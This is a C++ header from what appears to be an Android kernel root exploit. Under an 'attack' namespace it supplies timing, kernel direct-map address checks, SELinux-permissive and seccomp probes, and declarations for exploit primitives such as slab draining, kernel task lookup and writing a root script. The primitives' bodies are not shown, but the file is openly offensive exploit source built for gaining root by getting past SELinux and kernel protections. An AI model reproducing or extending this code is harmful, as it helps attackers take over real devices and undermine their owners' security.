#ifndef LSPRIVILEGE_EXPLOIT_OPS_HPP
#define LSPRIVILEGE_EXPLOIT_OPS_HPP

#include "kernel/constants.hpp"
#include "platform/selinux.hpp"
#include "profile/model.h"
#include "support/log_flush.hpp"
#include "support/logging.h"
#include "support/native_resource.hpp"
#include "support/status.hpp"
#include "support/time.h"

#include <array>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <fcntl.h>
#include <unistd.h>

namespace lsprivilege::attack {
    /* Shared timeline and execution-settings accessors. These stay inline so the
 * hot paths (PI workers) keep the exact code shape they had when this lived
 * in main.cpp. */
    inline struct timespec &exploit_t0(void) {
        static struct timespec t0;
        return t0;
    }

    inline void timer_reset(void) {
        clock_gettime(CLOCK_MONOTONIC, &exploit_t0());
    }

    inline double timer_ms(void) {
        return lsprivilege::runtime_time::runtime_elapsed_ms(&exploit_t0());
    }

        inline int32_t in_direct_map(uintptr_t target) {
        return target > lsprivilege::kernel::DIRECT_MAP_BASE &&
               target < lsprivilege::kernel::g_direct_map_end;
    }

    inline int32_t check_selinux_off(void) {
        /* untrusted_app often cannot read enforce while SELinux is enforcing,
         * so OpenFailed is not treated as permissive. ReadFailed preserves the
         * legacy zero-initialized-buffer outcome. */
        const platform::EnforceStatus status = platform::read_enforce();
        return (status == platform::EnforceStatus::Permissive ||
                status == platform::EnforceStatus::ReadFailed)
                       ? 1
                       : 0;
    }

    inline int32_t enforce_readable(void) {
        return platform::read_enforce() != platform::EnforceStatus::OpenFailed
                       ? 1
                       : 0;
    }

    inline int32_t process_has_seccomp(void) {
        /* The app flow runs inside zygote, whose seccomp filter blocks
     * finit_module(2). The adb/shell flow has no filter (Seccomp: 0), and
     * fork() inherits that, so the W2 child does not need W3 there. */
        FILE *status = fopen("/proc/self/status", "r");
        if (!status) return 0;
        auto close_status = lsprivilege::support::make_scope_exit(
            [status]() noexcept { fclose(status); });
        char line[256];
        int32_t seccomp = 0;
        while (fgets(line, sizeof(line), status)) {
            if (strncmp(line, "Seccomp:", 8) == 0) {
                seccomp = atoi(line + 8);
                break;
            }
        }
        return seccomp != 0;
    }

    /* Launch: profile installation, validation and address resolution. */
    void log_execution_settings(const struct lsprivilege::profile::kernel_offsets *profile);

    void resolve_profile_addresses(void);

    void install_profile(const struct lsprivilege::profile::kernel_offsets &decoded);

    /* Attack primitives that stay in exploit_ops.cpp. */
    void apply_iomem_cache(void);

    void slab_drain(void);

    void write_root_script(void);

    uintptr_t perf_find_task(void);

    /* One labeled timing line plus a log flush; a function keeps the call-site
     * shape the TIMER macro had, without the macro. */
    inline void timer_mark(const char *label) {
        pr_info("[T+%.0fms] %s\n", timer_ms(), label);
        lsprivilege::support::log_sync();
    }
} // namespace lsprivilege::attack

#endif
